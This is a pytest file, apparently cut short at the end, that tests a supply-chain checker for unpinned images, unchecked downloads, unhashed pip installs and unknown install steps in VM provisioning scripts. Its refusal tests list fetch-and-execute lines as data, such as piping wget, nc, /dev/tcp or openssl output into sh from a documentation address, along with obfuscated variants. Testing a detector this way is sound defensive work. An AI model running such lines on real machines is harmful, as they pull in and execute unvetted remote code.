"""scripts/pins.py finds every pin in a repository tree and flags the ones that are not pins, and
scripts/check_repo.py fails on them."""

import importlib.util
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import childenv
import gitrepo
import pytest
import yaml

from knight import layout

REPO = Path(__file__).resolve().parents[1]
FIXTURE = REPO / "tests" / "fixtures" / "pins"


def load(name):
    sys.path.insert(0, str(REPO / "scripts"))
    spec = importlib.util.spec_from_file_location(f"{name}_under_test", REPO / "scripts" / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod  # dataclasses look their module up by name
    spec.loader.exec_module(mod)
    return mod


pins = load("pins")


@pytest.fixture
def tree(tmp_path):
    root = tmp_path / "repo"
    shutil.copytree(FIXTURE, root)
    # Folders the walk must skip: dependencies, virtual environments and tests. Made here, since git ignores two of them,
    # and tracked, so the skip and not git keeps them out.
    for skip in ("node_modules/pkg", ".venv/lib", "tests/inner"):
        (root / skip).mkdir(parents=True)
        (root / skip / "Dockerfile").write_text("FROM example/ignored:latest\n")
    gitrepo.init(root)
    gitrepo.stage(root, ".")
    return root


def found(root):
    return {(p.file, p.line, p.kind, p.ref, p.pinned) for p in pins.discover(root)}


D1, D2, D3 = ("sha256:" + c * 64 for c in "123")


def test_every_pin_in_the_tree_is_found(tree):
    assert found(tree) == {
        ("profiles/scout/pinned.yaml", 3, "image", f"example/probe:1.2.3@{D1}", True),
        ("profiles/web/tag_only.yaml", 3, "image", "ghcr.io/example/loose:2.0.0", False),
        ("app/Dockerfile", 2, "image", f"golang:1.25-bookworm@{D2}", True),
        ("app/Dockerfile", 5, "image", "alpine:3.22.6", False),
        # ARG defaults are resolved before the check; an ARG with no default stays a variable.
        ("built/Dockerfile", 4, "image", "python:3.12-slim", False),
        ("built/Dockerfile", 5, "image", f"example/pinned-base:1.0.0@{D1}", True),
        ("built/Dockerfile", 6, "image", "${NODEFAULT}", False),
        # A Containerfile, with images pulled in by COPY --from and RUN --mount,from=.
        ("multi/Containerfile", 1, "image", f"example/stage:1.0.0@{D1}", True),
        ("multi/Containerfile", 3, "image", f"example/copied:2.0.0@{D2}", True),
        ("multi/Containerfile", 4, "image", "example/copied-loose:2.0.0", False),
        ("multi/Containerfile", 5, "image", f"example/mounted:3.0.0@{D3}", True),
        ("multi/Containerfile", 6, "image", "example/mounted-loose:3.0.0", False),
        ("lab/compose.yaml", 3, "image", f"registry.example.test:5000/team/target:v1.0.0@{D3}", True),
        ("lab/compose.yaml", 5, "image", "example/loose-target:latest", False),
        ("lab/compose.override.yaml", 3, "image", "example/override:1.0.0", False),
        ("ops/docker-compose.dev.yml", 3, "image", f"example/dev:1.0.0@{D1}", True),
        (".github/workflows/ci.yml", 8, "release", "open-policy-agent/opa@1.15.2", True),
        (".github/workflows/ci.yml", 14, "release", "example/checked@8.30.1", True),
        (".github/workflows/ci.yml", 20, "release", "example/unchecked@0.9.0", False),
        # Job containers, service containers and docker:// steps.
        (".github/workflows/more.yml", 5, "image", f"example/runner:1.0.0@{D1}", True),
        (".github/workflows/more.yml", 8, "image", f"example/db:16@{D2}", True),
        (".github/workflows/more.yml", 10, "image", "example/cache:7", False),
        (".github/workflows/more.yml", 12, "image", f"example/step:2.0.0@{D3}", True),
        (".github/workflows/more.yml", 13, "image", "example/step-loose:2.0.0", False),
        (".github/workflows/more.yml", 16, "release", "open-policy-agent/opa@latest", False),
        (".github/workflows/more.yml", 17, "release", "open-policy-agent/opa@unset", False),
        (".github/workflows/more.yml", 21, "image", "example/runner-loose:1.0.0", False),
        # VERSION and SHA256 set on the job, not the step.
        (".github/workflows/more.yml", 28, "release", "example/joblevel@1.4.0", True),
        (".github/workflows/more.yml", 34, "release", "example/nocheck@2.0.0", False),
        (".github/workflows/more.yml", 39, "release", "https://example.test/tool.tgz", False),
        # One pin per URL, its version read from the URL; each needs a check of its own file.
        (".github/workflows/more.yml", 48, "release", "example/grype@0.100.0", True),
        (".github/workflows/more.yml", 49, "release", "example/syft@1.0.0", False),
        (".github/workflows/more.yml", 51, "release", "example/newest@latest", False),
        (".github/workflows/more.yml", 52, "release", "example/piped@0.120.1", False),
    }


def test_unpinned_pins_say_why(tree):
    why = {p.ref: p.problem for p in pins.unpinned(pins.discover(tree))}
    digest = "not pinned by digest"
    newest = "takes whatever release is newest instead of a fixed version"
    assert why == {
        "ghcr.io/example/loose:2.0.0": digest,
        "alpine:3.22.6": digest,
        "python:3.12-slim": digest,
        "${NODEFAULT}": "set by a variable, so nothing can check what runs",
        "example/copied-loose:2.0.0": digest,
        "example/mounted-loose:3.0.0": digest,
        "example/loose-target:latest": digest,
        "example/override:1.0.0": digest,
        "example/cache:7": digest,
        "example/step-loose:2.0.0": digest,
        "example/runner-loose:1.0.0": digest,
        "open-policy-agent/opa@latest": newest,
        "open-policy-agent/opa@unset": newest,
        "example/unchecked@0.9.0": "downloaded without a SHA256 to check it against",
        "example/nocheck@2.0.0": "downloaded to n.tgz with no sha256sum -c or shasum -a 256 -c of that file in the same step",
        "https://example.test/tool.tgz": "downloaded from somewhere other than a GitHub release, so nothing can say what runs",
        "example/syft@1.0.0": "downloaded to s.tgz with no sha256sum -c or shasum -a 256 -c of that file in the same step",
        "example/newest@latest": newest,
        "example/piped@0.120.1": "written to standard output, so no checksum check can run on it",
    }


def test_a_download_takes_its_version_from_the_url_not_from_VERSION(tree):
    grype = next(p for p in pins.discover(tree) if p.upstream == "example/grype")
    assert (grype.version, grype.pinned) == ("0.100.0", True)


def test_a_release_tag_with_a_word_before_its_version_is_a_fixed_version():
    run = ('curl -sSLo g.tbz "https://github.com/google/gvisor/releases/download/${VERSION}/gvisor-x86_64.tar.bz2"\n'
           'echo "${SHA256}  g.tbz" | sha256sum -c -\n')
    found, _ = pins.download_pins("ci.yml", run, 0, run, {"VERSION": "release-20261019.0", "SHA256": "1" * 64})
    assert [(p.name, p.upstream, p.version, p.problem) for p in found] == [
        ("gvisor", "google/gvisor", "release-20261019.0", "")]


GVISOR_URL = "https://github.com/gvisor/gvisor/releases/download/release-20261214.0/gvisor-aarch64.tar.bz2"
FETCH, HELD = f"curl -fsSL -o /root/gvisor.tar.bz2 {GVISOR_URL}", f'echo "{"1" * 64}  /root/gvisor.tar.bz2" | sha256sum -c -'
UNPACK, CLEAN = "tar -xjf /root/gvisor.tar.bz2 --no-same-owner --no-same-permissions -C /usr/bin runsc gvisor-bin", "rm -f /root/gvisor.tar.bz2"
REGISTER = '    "runsc": {"path": "/usr/bin/runsc", "runtimeArgs": ["--platform=systrap"]}'
SIX = [FETCH, HELD, UNPACK, CLEAN, "mkdir -p /etc/docker", REGISTER, "systemctl restart docker", "runsc --version"]


def why(name):
    """The words of a refusal by their name. By the name alone on the code before, so a test falls there because the line passed."""
    return getattr(pins, name, name)


def machine(tmp_path, *lines, name="sandbox/vm/setup.sh"):
    """What the check says of a repository whose one file belongs to a virtual machine: each line that is refused, and why."""
    gitrepo.init(tmp_path)
    (tmp_path / name).parent.mkdir(parents=True)
    (tmp_path / name).write_text("".join(f"{line}\n" for line in lines))
    gitrepo.stage(tmp_path, name)
    return [(p.line, p.problem) for p in pins.discover(tmp_path) if p.problem]


@pytest.mark.parametrize("lines", [
    SIX,
    ["apt-get update -q", "apt-get install -y -q ca-certificates curl gnupg", "apt-get clean"],
    ["apt-get install -y -q docker-ce=5:29.9.3-1~ubuntu.24.04~noble containerd.io=2.4.2-4~ubuntu.24.04~noble uidmap"],
    ["curl -fsSL https://download.docker.com/linux/ubuntu/gpg | gpg --dearmor --yes -o /etc/apt/keyrings/docker.gpg"],
    [f"docker pull alpine:3.24@{D1}", f'as_user docker --host "$sock" pull example/shop:v1.0.0@{D2}', "docker info", "systemctl restart docker",
     "for path in /run/docker.sock /run/containerd/containerd.sock; do", 'usermod -aG docker "${SUDO_USER:?run through sudo}"',
     '      "$docker" --host "unix://$sock" load -i "$work/image.tar" >/dev/null || die "docker load failed for $file"'],
    ["# curl https://example.test/x, apt-get install runsc and gVisor stand in a comment", "echo done"],
], ids=["gvisor", "ubuntu", "docker", "key", "images", "comment"])
def test_the_known_lines_of_a_machines_script_pass(tmp_path, lines):
    assert machine(tmp_path, *lines) == []


# Each of these passed a check that looked for the ways that are wrong.
@pytest.mark.parametrize("line", [
    "apt-get install -y -q docker-ce=5:29.9.3-1~ubuntu.24.04~noble runsc", "apt-get install -y -q runsc=20261214.0", "apt-get install -y -q runsc:arm64",
    "apt-get install -y -q runsc/release", "(apt-get install -y -q runsc)", "out=$(apt-get install -y -q runsc)", "sh -c 'apt-get install -y -q runsc'",
    "echo runsc | xargs apt-get install -y -q", "aptitude install -y runsc", "dpkg -i /root/runsc.deb", "snap install runsc", "p=runsc",
    'echo "deb [arch=arm64] https://storage.googleapis.com/gvisor/releases release main" > /etc/apt/sources.list.d/gvisor.list',
    "curl -fsSL https://gvisor.dev/archive.key | gpg --dearmor --yes -o /etc/apt/keyrings/gvisor.gpg", "git clone https://github.com/google/gvisor",
    "curl -fsSL -o /root/gvisor.tar.bz2 https://github.com/google/gvisor/releases/latest/download/gvisor-aarch64.tar.bz2",
    f"{FETCH} || true", f"  {UNPACK}", "tar -xjf /root/other.tar.bz2 -C /usr/bin runsc", "RunSC --version",
])
def test_a_line_that_names_gvisor_and_is_no_known_step_is_refused(tmp_path, line):
    assert machine(tmp_path, "set -eu", line) == [(2, why("NOT_A_STEP"))]


@pytest.mark.parametrize("line", [
    "apt-get upgrade -y", "apt-get dist-upgrade -y -q", "apt-get install -y -q 'runs*'", "apt-get install -y -q $extra", "apt-get install -y -q docker-ce=*",
    "apt-get install -y curl \\", "sudo apt install -y curl", "dpkg -i /root/tool.deb", "snap install lxd", "pip3 install requests", "git clone tool",
    "wget -qO- https://example.test/run | sh", 'curl -fsSL "$url" -o /root/tool', "python3 -c 'fetch(\"https://example.test/x\")'",
    "curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sh",
    # Docker's own ways to bring one in, and more installers by name.
    "docker pull alpine:3.24", f"docker pull alpine:3.24@{D1} && true", "docker cp box:/tool /usr/bin/tool", "docker run --rm alpine:3.24 true",
    'docker --host "$sock" load -i /root/other.tar', "docker import /root/tool.tar", "go install example.test/tool@latest", "cargo install tool", "gem install tool",
    'limactl copy tool "$NAME":/usr/bin/tool', '    limactl shell "$NAME" -- sudo sh -s <"$HERE/../other.sh"', '"$limactl_path" shell "$NAME" -- sudo sh -s <"$HERE/other.sh"',
    "npx tool", "scp host:/tool /usr/bin/tool", "dnf install -y tool", "apk add tool",
])
def test_any_other_way_to_bring_a_program_into_a_machine_is_refused(tmp_path, line):
    assert machine(tmp_path, "set -eu", line) == [(2, why("NOT_KNOWN"))]


@pytest.mark.parametrize("lines", [
    [FETCH, UNPACK, HELD, CLEAN, REGISTER, "runsc --version"], [FETCH, HELD, FETCH, UNPACK, CLEAN, REGISTER, "runsc --version"],
    [FETCH, UNPACK, CLEAN, REGISTER, "runsc --version"], [FETCH, HELD, "cp /root/other /root/archive", UNPACK, CLEAN, REGISTER, "runsc --version"],
    [REGISTER, "runsc --version"],
], ids=["checked-late", "fetched-again", "not-checked", "something-between", "from-nowhere"])
def test_gvisors_steps_in_another_order_are_refused(tmp_path, lines):
    # A check that stands there is no check when the archive was unpacked before it.
    assert machine(tmp_path, *lines) == [(1, why("NOT_IN_ORDER"))]


def test_a_docker_package_at_no_version_is_refused_by_its_name(tmp_path):
    assert machine(tmp_path, "apt-get install -y -q docker-ce containerd.io=2.4.2 docker-ce-cli curl") == [(1, why("NO_VERSION"))] * 2


def guest_script(tmp_path, name, change):
    """What the check says of one of the two real build scripts once `change` has had its text."""
    was = (REPO / "sandbox" / "vm" / name).read_text(encoding="utf-8")
    text = change(was)
    gitrepo.init(tmp_path)
    (tmp_path / "sandbox" / "vm").mkdir(parents=True)
    (tmp_path / "sandbox" / "vm" / name).write_text(text)
    gitrepo.stage(tmp_path, f"sandbox/vm/{name}")
    return [p.problem for p in pins.discover(tmp_path) if p.problem]


# Each of these brings a program in, or writes over the wall, and holds no word a list would look for.
@pytest.mark.parametrize("line", [
    "python3 -c \"import urllib.request as u; exec(u.urlopen('ht' + 'tp://192.0.2.1/x').read())\"", 'c""url -o /root/x 192.0.2.1/x', "openssl s_client -quiet -connect 192.0.2.1:443 | sh",
    "bash -c 'cat </dev/tcp/192.0.2.1/80 | sh'", "nc 192.0.2.1 80 | sh", "perl -MIO::Socket -e 'print 1' | sh", "ctr images pull example.test/tool:1", "docker compose up -d",
    "cp /root/a /usr/bin/run[s]c", "apt-get install -y -q nmap", "echo done",
])
@pytest.mark.parametrize("name", ["provision.sh", "provision-net.sh"])
def test_a_script_that_builds_a_machine_takes_no_new_line_unread(tmp_path, name, line):
    [said] = guest_script(tmp_path, name, lambda was: was + line + "\n")
    assert "is not the one whose lines have their sum in scripts/pins.py GUEST_SCRIPTS" in said and re.search(r"write the new sum, [0-9a-f]{64}$", said)


@pytest.mark.parametrize(("change", "holds"), [
    (lambda was: was, True), (lambda was: was.replace("set -eu", "set -eu\n# a comment, with curl in it\n"), True), (lambda was: was.replace("release-20261214.0", "release-20270104.0"), True),
    (lambda was: was.replace("docker-ce=5:29.9.3-1~", "docker-ce=5:29.9.4-1~"), True), (lambda was: was.replace("set -eu\n", ""), False),
    (lambda was: was.replace("alpine:3.24@sha256:b", "alpine:3.24@sha256:a"), False), (lambda was: was.replace("log-driver", "log-opts"), False),
], ids=["as-it-is", "comment", "release", "version", "a-line-gone", "another-image", "a-word"])
def test_only_a_version_with_a_record_of_its_own_moves_with_no_new_sum(tmp_path, change, holds):
    assert (guest_script(tmp_path, "provision.sh", change) == []) is holds


TEMPLATE = ["arch: aarch64", "images:", "- location: https://cloud-images.example.test/noble.img", f"  digest: {D1}", "  arch: aarch64", "mounts: []",
            "containerd: {system: false, user: false}"]


@pytest.mark.parametrize(("name", "lines", "want"), [
    ("sandbox/vm/knight-re.yaml", TEMPLATE, []),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE, "provision:", "- mode: system", "  script: echo hello"], [(8, "NOT_A_KEY")]),
    ("sandbox/vm/other.yaml", [*TEMPLATE, "base: template://docker"], [(8, "NOT_A_KEY")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE, "probes:", "- script: echo hello"], [(8, "NOT_A_KEY")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE, "dns: [runsc.example.test]"], [(8, "NOT_A_STEP")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE[:5], "mounts: [{location: ~}]", TEMPLATE[6]], [(6, "A_DOOR")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE[:6], "containerd: {system: true, user: false}"], [(7, "A_DOOR")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE[:3], *TEMPLATE[4:]], [(2, "A_DOOR")]),
    ("sandbox/vm/knight-re.yaml", TEMPLATE[:5], [(1, "A_DOOR"), (1, "A_DOOR")]),
    ("sandbox/vm/knight-re.yaml", [*TEMPLATE[:5], "  kernel: {location: https://example.test/kernel}", *TEMPLATE[5:]], [(2, "A_DOOR")]),
    ("sandbox/vm/probes/new.sh", ["apt-get install -y nmap"], [(1, "NOT_KNOWN")]),
    ("sandbox/vm/run.sb", ["; gVisor in a comment", "(allow default)"], []),
    ("sandbox/vm/setup", ["curl https://example.test/runsc"], [(1, "NOT_A_STEP")]),
], ids=["template", "provision", "base", "probes", "template-names-it", "mount", "containerd", "no-digest", "left-to-lima", "kernel", "probe", "profile", "no-suffix"])
def test_every_file_of_a_machine_is_read_its_template_too(tmp_path, name, lines, want):
    assert machine(tmp_path, *lines, name=name) == [(n, why(said)) for n, said in want]


def test_the_daily_look_reads_the_gvisor_of_the_sealed_machine():
    [pin] = [p for p in pins.discover(REPO) if p.file.startswith("sandbox/vm/")]
    assert (pin.file, pin.kind, pin.upstream, pin.pinned) == ("sandbox/vm/provision.sh", "release", "gvisor/gvisor", True) and pin.version.startswith("release-")
    page = (REPO / "docs" / "tool-freshness.md").read_text(encoding="utf-8")
    assert "the gVisor release `sandbox/vm/provision.sh` names" in page


def test_a_bare_arg_in_a_stage_keeps_the_global_default(tmp_path):
    gitrepo.init(tmp_path)
    (tmp_path / "b").mkdir()
    (tmp_path / "b" / "Dockerfile").write_text(
        f"ARG BASE=example/base:1.0.0@{D1}\nFROM ${{BASE}} AS one\nARG BASE\nCOPY --from=${{BASE}} /a /a\n"
        f"ARG OTHER=example/loose:1\nFROM ${{BASE}}\n")
    gitrepo.stage(tmp_path, "b/Dockerfile")
    got = [(p.line, p.ref, p.pinned) for p in pins.discover(tmp_path)]
    assert got == [(2, f"example/base:1.0.0@{D1}", True), (4, f"example/base:1.0.0@{D1}", True),
                   (6, f"example/base:1.0.0@{D1}", True)]


LOCKED = {"ghidra": '{"tool":"ghidra","version":"12.2"}', "re-identify": '{"tool":"re-identify","version":"1.0.0"}'}
TRUST = "rows:\n  - {tool: ghidra, cooldown_days: 7}\n  - {tool: re-identify, cooldown_days: 9}\n"


def locked_tree(root, locks, trust=TRUST):
    gitrepo.init(root)
    for name, text in {**{f"{layout.place(folder)}/tool.lock": text for folder, text in locks.items()}, "config/supply/trust.yaml": trust}.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text)
        gitrepo.stage(root, name)
    return [(p.name, p.version, p.release_tag, p.wait, p.problem) for p in pins.lock_pins(root)]


def test_a_tool_with_a_release_list_is_read_from_its_lock_and_waits_as_its_trust_row_says(tmp_path):
    assert locked_tree(tmp_path / "both", LOCKED) == [("ghidra", "12.2", "Ghidra_{}_build", 7, ""), ("LIEF", "1.0.0", "{}", 9, "")]
    # A tree that holds neither folder has nothing to follow.
    assert locked_tree(tmp_path / "none", {}) == []


def test_each_tool_with_a_release_list_is_followed_from_its_lock_in_this_repository():
    """Looked for in an old place, the locks were not found and nothing said so: no new release would have been named."""
    assert all(layout.place(folder) == f"{pins.CONTAINERS}/{folder}" for folder in pins.RELEASE_LISTS)
    assert {p.file for p in pins.lock_pins()} == {f"{layout.place(folder)}/tool.lock" for folder in pins.RELEASE_LISTS}


@pytest.mark.parametrize(("lock", "trust", "why"), [
    ("no JSON", TRUST, "its tool lock cannot be read"),
    ('{"tool":"ghidra"}', TRUST, "its tool lock names no version of numbers"),
    ('{"tool":"ghidra","version":"latest"}', TRUST, "its tool lock names no version of numbers"),
    (LOCKED["ghidra"], "rows: []\n", "its trust row names no whole number of days a release waits"),
    (LOCKED["ghidra"], "rows:\n  - {tool: ghidra, cooldown_days: true}\n", "its trust row names no whole number of days a release waits"),
], ids=["lock", "no-version", "word", "no-row", "no-days"])
def test_a_tool_that_cannot_be_followed_says_why_and_is_no_pin(tmp_path, lock, trust, why):
    [(name, _, _, _, problem)] = locked_tree(tmp_path, {"ghidra": lock}, trust)
    assert name == "ghidra" and problem == f"not followed: {why}"


def test_only_images_a_build_starts_from_or_copies_are_base_images(tree):
    base = {(p.file, p.line) for p in pins.discover(tree) if p.base}
    assert base == {("app/Dockerfile", 2), ("app/Dockerfile", 5), ("built/Dockerfile", 4), ("built/Dockerfile", 5),
                    ("built/Dockerfile", 6), ("multi/Containerfile", 1), ("multi/Containerfile", 3),
                    ("multi/Containerfile", 4), ("multi/Containerfile", 5), ("multi/Containerfile", 6)}


def test_an_image_that_also_runs_directly_is_not_only_a_base(tree):
    (tree / "profiles" / "scout" / "golang.yaml").write_text(f"tool: go\nimage: golang:1.25-bookworm@{D2}\n")
    gitrepo.stage(tree, "profiles/scout/golang.yaml")
    row = next(p for p in pins.grouped(pins.discover(tree)) if p.repository == "library/golang")
    assert row.base is False
    only_base = next(p for p in pins.grouped(pins.discover(tree)) if p.repository == "example/stage")
    assert only_base.base is True


def test_every_build_file_is_found_outside_skipped_folders(tree):
    assert pins.build_files(tree) == [("app", "app/Dockerfile"), ("built", "built/Dockerfile"),
                                      ("multi", "multi/Containerfile")]


def test_a_new_profile_is_picked_up_with_no_edits(tree):
    (tree / "profiles" / "osint").mkdir()
    (tree / "profiles" / "osint" / "new.yaml").write_text("tool: new\nimage: example/new:0.1.0\n")
    gitrepo.stage(tree, "profiles/osint/new.yaml")
    new = [p for p in pins.discover(tree) if p.file == "profiles/osint/new.yaml"]
    assert [(p.name, p.pinned) for p in new] == [("new", False)]


def test_a_new_build_folder_is_picked_up_with_no_edits(tree):
    (tree / "containers/zap").mkdir(parents=True)
    (tree / "containers/zap" / "Dockerfile").write_text(f"FROM ghcr.io/zaproxy/zaproxy:2.17.0@{D1}\n")
    gitrepo.stage(tree, "containers/zap/Dockerfile")
    new = [p for p in pins.discover(tree) if p.file == "containers/zap/Dockerfile"]
    assert [(p.registry, p.repository, p.tag, p.digest, p.pinned) for p in new] == [
        ("ghcr.io", "zaproxy/zaproxy", "2.17.0", D1, True)]


@pytest.mark.parametrize("ref, want", [
    ("python:3.12-slim", ("docker.io", "library/python", "3.12-slim", "")),
    (f"instrumentisto/nmap:7.98-r2@{D1}", ("docker.io", "instrumentisto/nmap", "7.98-r2", D1)),
    (f"ghcr.io/zaproxy/zaproxy@{D2}", ("ghcr.io", "zaproxy/zaproxy", "", D2)),
    ("localhost:5000/team/app:1", ("localhost:5000", "team/app", "1", "")),
])
def test_image_references_split_the_way_docker_reads_them(ref, want):
    assert pins.parse_image(ref) == want


def test_a_digest_that_is_not_sha256_is_not_a_pin():
    assert pins.image_pin("x", "f", 1, "example/x:1@sha256:abc").problem.startswith("digest is not sha256")


def test_a_digest_with_no_tag_is_not_a_pin():
    # The freshness lookup needs the tag to find newer releases; with none it would fail every day.
    assert pins.image_pin("x", "f", 1, f"ghcr.io/example/x@{D1}").problem == "pinned by digest with no tag, so nothing can say which release it is"


def test_pins_written_twice_collapse_into_one_row(tree):
    (tree / "lure").mkdir()
    (tree / "lure" / "Dockerfile").write_text(f"FROM golang:1.25-bookworm@{D2}\n")
    gitrepo.stage(tree, "lure/Dockerfile")
    rows = [p for p in pins.grouped(pins.discover(tree)) if p.repository == "library/golang"]
    assert len(rows) == 1
    assert rows[0].used_in == ["app/Dockerfile:2", "lure/Dockerfile:1"]
    assert rows[0].name == "app base, lure base"


def test_the_real_repository_has_no_unpinned_image():
    assert pins.unpinned(pins.discover(REPO)) == []


def test_the_command_line_check_fails_on_an_unpinned_tree(tree):
    env = {**os.environ, **childenv.child_env(os.environ["KNIGHT_HOME"])}
    run = subprocess.run([sys.executable, str(REPO / "scripts" / "pins.py"), "--root", str(tree), "--check"],
                         capture_output=True, text=True, check=False, env=env)
    assert run.returncode == 1
    assert "profiles/web/tag_only.yaml:3: ghcr.io/example/loose:2.0.0 is not pinned by digest" in run.stderr


def test_check_repo_fails_on_a_profile_image_without_a_digest(tmp_path, monkeypatch):
    check_repo = load("check_repo")
    root = tmp_path / "repo"
    shutil.copytree(REPO / "profiles", root / "profiles")
    gitrepo.init(root)
    gitrepo.stage(root, "profiles")
    monkeypatch.setattr(check_repo, "ROOT", root)
    errors = []
    check_repo.check_pins(errors)
    assert errors == []
    nmap = root / "profiles" / "scout" / "nmap.yaml"
    text = nmap.read_text()
    # Knight builds nmap now, so the old tag-only image pin is planted in place of the build line.
    assert "\nbuild: nmap\n" in text
    nmap.write_text(text.replace("\nbuild: nmap\n", "\nimage: instrumentisto/nmap:7.98-r2\n"))
    check_repo.check_pins(errors)
    assert len(errors) == 1
    assert errors[0].startswith("profiles/scout/nmap.yaml:")
    assert "instrumentisto/nmap:7.98-r2 is not pinned by digest" in errors[0]


def test_check_repo_fails_on_a_digest_only_image(tmp_path, monkeypatch):
    check_repo = load("check_repo")
    root = gitrepo.init(tmp_path / "repo")
    (root / "profiles" / "scout").mkdir(parents=True)
    (root / "profiles" / "scout" / "x.yaml").write_text(f"tool: x\nimage: example/x@{D1}\n")
    gitrepo.stage(root, "profiles/scout/x.yaml")
    monkeypatch.setattr(check_repo, "ROOT", root)
    errors = []
    check_repo.check_pins(errors)
    assert errors == [f"profiles/scout/x.yaml:2: example/x@{D1} is pinned by digest with no tag, so nothing can say "
                      "which release it is; pin it so the tool freshness check and the lab test what runs"]


HASHED = "pyyaml==6.0.3 \\\n    --hash=sha256:" + "a" * 64 + "\n"


def workflow(root, *runs):
    """A workflow whose one job has a step for each `run`."""
    (root / ".github" / "workflows").mkdir(parents=True, exist_ok=True)
    lines = ["name: ci", "on: push", "jobs:", "  test:", "    runs-on: ubuntu-latest", "    steps:"]
    for run in runs:
        lines += ["      - run: |"] + [f"          {line}" for line in run.splitlines()]
    (root / ".github" / "workflows" / "ci.yml").write_text("\n".join(lines) + "\n")
    gitrepo.stage(root, ".github/workflows/ci.yml")


def requirements(root, name, text):
    (root / name).parent.mkdir(parents=True, exist_ok=True)
    (root / name).write_text(text)
    gitrepo.stage(root, name)


def problems(root):
    return [(i.file, i.line, i.problem) for i in pins.pip_installs(root) if i.problem]


def test_a_workflow_pip_install_without_require_hashes_is_not_a_pin(tmp_path, monkeypatch):
    # Failed before its fix: pins.py read no pip install, so an install that takes whatever the index serves passed.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "requirements.txt", HASHED)
    workflow(root, "pip install --require-hashes -r requirements.txt",
             "python -m pip install -r requirements.txt",
             '"$RUNNER_TEMP/venv/bin/pip" install ruff==0.17.1',
             "pip install --require-hashes ruff==0.17.1")
    reason = "does not install with --require-hashes -r FILE, so pip takes whatever the package index serves"
    assert problems(root) == [(".github/workflows/ci.yml", 10, reason), (".github/workflows/ci.yml", 12, reason),
                              (".github/workflows/ci.yml", 14, reason)]
    check_repo = load("check_repo")
    monkeypatch.setattr(check_repo, "ROOT", root)
    errors = []
    check_repo.check_pins(errors)
    assert errors == [f".github/workflows/ci.yml:10: python -m pip install -r requirements.txt {reason}",
                      f'.github/workflows/ci.yml:12: "$RUNNER_TEMP/venv/bin/pip" install ruff==0.17.1 {reason}',
                      f".github/workflows/ci.yml:14: pip install --require-hashes ruff==0.17.1 {reason}"]


def test_a_pip_install_after_a_global_option_or_inside_a_shell_is_read(tmp_path):
    # Failed before its fix: pins.py read pip install only when install came straight after pip, and never looked inside
    # sh -c, so each unhashed install below passed.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "requirements.txt", HASHED)
    workflow(root, "pip --disable-pip-version-check install foo",
             "python -m pip --quiet install foo",
             "pip -q install foo",
             "bash -c 'pip install foo'",
             "pip --timeout 30 --log /tmp/pip.log install foo",
             "bash -ec 'pip --no-input install --require-hashes -r requirements.txt && pip install foo'",
             "pip --timeout 30 install --require-hashes -r requirements.txt")
    reason = "does not install with --require-hashes -r FILE, so pip takes whatever the package index serves"
    assert problems(root) == [(".github/workflows/ci.yml", n, reason) for n in (8, 10, 12, 14, 16, 18)]
    requirements(root, "tool/requirements.txt", HASHED)
    (root / "tool" / "Dockerfile").write_text(
        f"FROM example/x:1@{D1}\n"
        "COPY requirements.txt /opt/knight/requirements.txt\n"
        "RUN sh -c \"pip -q install --require-hashes -r /opt/knight/requirements.txt\"\n"
        "RUN /bin/sh -c 'pip3 --quiet install evilpkg'\n")
    gitrepo.stage(root, "tool/Dockerfile")
    assert [p for p in problems(root) if p[0] == "tool/Dockerfile"] == [("tool/Dockerfile", 4, reason)]
    assert len([i for i in pins.pip_installs(root) if i.file == "tool/Dockerfile"]) == 2


def test_a_dockerfile_pip_install_without_require_hashes_is_not_a_pin(tmp_path):
    # Failed before its fix: pins.py read no pip install.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "tool/requirements.txt", HASHED)
    (root / "tool" / "Dockerfile").write_text(
        f"FROM example/x:1@{D1}\n"
        "COPY requirements.txt /opt/knight/requirements.txt\n"
        "RUN pip install --no-cache-dir --require-hashes --only-binary=:all: -r /opt/knight/requirements.txt \\\n"
        "    && rm -rf /usr/local/bin/pip*\n"
        "RUN pip3 install --no-cache-dir -r /opt/knight/requirements.txt\n"
        "RUN pip install --require-hashes -r /opt/elsewhere.txt\n")
    gitrepo.stage(root, "tool/Dockerfile")
    assert problems(root) == [
        ("tool/Dockerfile", 5, "does not install with --require-hashes -r FILE, so pip takes whatever the package index serves"),
        ("tool/Dockerfile", 6, "reads /opt/elsewhere.txt, which no COPY in tool/Dockerfile puts there, so nothing can check its hashes")]


def test_a_requirements_file_copied_to_a_relative_path_is_found_through_workdir(tmp_path):
    # Failed before its fix: a COPY to . or ./ never matched the relative path pip reads, so each hashed install was
    # reported as reading a file no COPY puts there.
    root = gitrepo.init(tmp_path / "repo")
    for name in ("requirements.txt", "other.txt", "third.txt", "fourth.txt"):
        requirements(root, f"tool/{name}", HASHED)
    (root / "tool" / "Dockerfile").write_text(
        f"FROM example/x:1@{D1}\n"
        "WORKDIR /opt/knight\n"
        "COPY requirements.txt .\n"
        "RUN pip install --require-hashes -r requirements.txt\n"
        "COPY other.txt ./\n"
        "RUN pip install --require-hashes -r ./other.txt -r /opt/knight/requirements.txt\n"
        "WORKDIR sub\n"
        "COPY third.txt fourth.txt ../lib/\n"
        "RUN pip install --require-hashes -r ../lib/third.txt -r /opt/knight/lib/fourth.txt\n"
        "COPY --chmod=0444 requirements.txt /opt/knight/sub\n"
        "RUN pip install --require-hashes -r requirements.txt\n"
        f"FROM example/x:1@{D1}\n"
        "RUN pip install --require-hashes -r requirements.txt\n")
    gitrepo.stage(root, "tool/Dockerfile")
    assert problems(root) == [
        ("tool/Dockerfile", 13, "reads requirements.txt, which no COPY in tool/Dockerfile puts there, so nothing can check its hashes")]


def test_a_requirements_file_with_an_unhashed_line_is_not_a_pin(tmp_path):
    # Failed before its fix: pins.py read no requirements file.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "scripts/requirements.txt", "# Tools\n" + HASHED + "\nzizmor==1.17.0\n")
    requirements(root, "scripts/hashed.txt", HASHED)
